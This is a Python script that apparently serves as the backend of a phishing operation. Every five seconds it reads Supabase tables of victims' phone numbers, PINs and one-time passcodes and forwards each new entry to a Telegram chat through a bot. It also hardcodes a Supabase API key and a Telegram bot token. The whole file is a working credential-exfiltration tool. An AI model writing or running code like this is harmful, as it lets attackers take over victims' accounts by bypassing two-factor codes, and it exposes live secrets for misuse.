import time
from supabase import create_client, Client
import telebot

# ------------------ CONFIG ------------------
SUPABASE_URL = "https://ibsruhyuchllgysnnalg.supabase.co"
SUPABASE_KEY = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6Imlic3J1aHl1Y2hsbGd5c25uYWxnIiwicm9sZSI6ImFub24iLCJpYXQiOjE3NzIwMDE2MjcsImV4cCI6MjA4NzU3NzYyN30.BoZ7uJlnFdxVCK-4ujH9EtMeeLguo57Zf0-DOXaUdmA"

TABLE_USERS = "users"
TABLE_OTPS = "otp_codes"

TELEGRAM_TOKEN = "8617577446:AAHNTghtC4MCLPBS5Vxr0SbS8wAGTWNMJtg"
CHAT_ID = 6203491244 # Replace with your Telegram chat ID
# --------------------------------------------

# Initialize clients
supabase: Client = create_client(SUPABASE_URL, SUPABASE_KEY)
bot = telebot.TeleBot(TELEGRAM_TOKEN)

# Track already sent records
sent_user_ids = set()
sent_otp_ids = set()

# ------------------------------
# Send User (Phone + PIN)
# ------------------------------
def send_user_message(phone, country_code, pin):
    message = (
        f"📩 NEW USER\n"
        f"Phone: {country_code}{phone}\n"
        f"PIN: {pin}"
    )
    bot.send_message(CHAT_ID, message)


# ------------------------------
# Send OTP
# ------------------------------
def send_otp_message(phone, dial_code, code):
    message = (
        f"✅ NEW OTP\n"
        f"Phone: {dial_code}{phone}\n"
        f"OTP: {code}"
    )
    bot.send_message(CHAT_ID, message)


print("🚀 Bot started. Polling for new records...")

while True:
    try:
        # ------------------------------
        # 1️⃣ CHECK USERS TABLE
        # ------------------------------
        users_response = supabase.table(TABLE_USERS).select("*").execute()
        users = users_response.data or []

        for row in users:
            user_id = row.get("id")

            if user_id and user_id not in sent_user_ids:
                phone = row.get("phone_number")
                country_code = row.get("country_code")
                pin = row.get("pin")

                send_user_message(phone, country_code, pin)
                sent_user_ids.add(user_id)
                print("✅ User sent:", phone)

        # ------------------------------
        # 2️⃣ CHECK OTP_CODES TABLE
        # ------------------------------
        otps_response = supabase.table(TABLE_OTPS).select("*").execute()
        otps = otps_response.data or []

        for row in otps:
            otp_id = row.get("id")

            if otp_id and otp_id not in sent_otp_ids:
                phone = row.get("phone_number")
                dial_code = row.get("dial_code")
                code = row.get("code")  # ✅ Correct column name

                send_otp_message(phone, dial_code, code)
                sent_otp_ids.add(otp_id)
                print("✅ OTP sent:", phone)

    except Exception as e:
        print("❌ Error:", e)

    time.sleep(5)
